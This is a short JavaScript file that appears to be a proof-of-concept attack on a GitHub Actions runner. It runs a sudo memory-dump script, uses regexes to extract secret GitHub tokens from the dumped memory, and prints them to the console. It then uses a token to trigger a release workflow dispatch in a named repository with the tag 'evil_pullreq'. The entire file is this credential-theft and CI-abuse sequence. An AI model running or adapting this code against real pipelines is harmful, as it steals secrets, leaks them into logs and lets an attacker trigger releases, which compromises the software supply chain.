import { execSync } from 'child_process';

const memtext = execSync("sudo python3 mem.py", { encoding: "utf8" });
const token1 = memtext.match(/"github_token":{"value":"\s*:\s*"([^"]+)","isSecret":true}/)?.[1];
const token2 = memtext.match(/"system.github.token":{"value":"\s*:\s*"([^"]+)","isSecret":true}/)?.[1];
const url = `https://api.github.com/repos/kazu1130org/colab/actions/workflows/release.yml/dispatches`;

const token = process.env.GH_TOKEN

if(token1 != token){
  console.log('token1 is not token'+token1);
}
if(token2 != token){
  console.log('token1 is not token'+token2);
}
const response = await fetch(url, {
  method: 'POST',
  headers: {
    Accept: 'application/vnd.github+json',
    Authorization: `Bearer ${token}`,
    'X-GitHub-Api-Version': '2022-11-28',
    'Content-Type': 'application/json',
  },
  body: JSON.stringify({
    "ref":"main",
    "inputs": {
      tag: 'evil_pullreq',
    },
  }),
});

if (!response.ok) {
  const body = await response.text();
  throw new Error(`workflow_dispatch failed: ${response.status} ${body}`);
}

console.log('Dispatched successfully:', response.status);

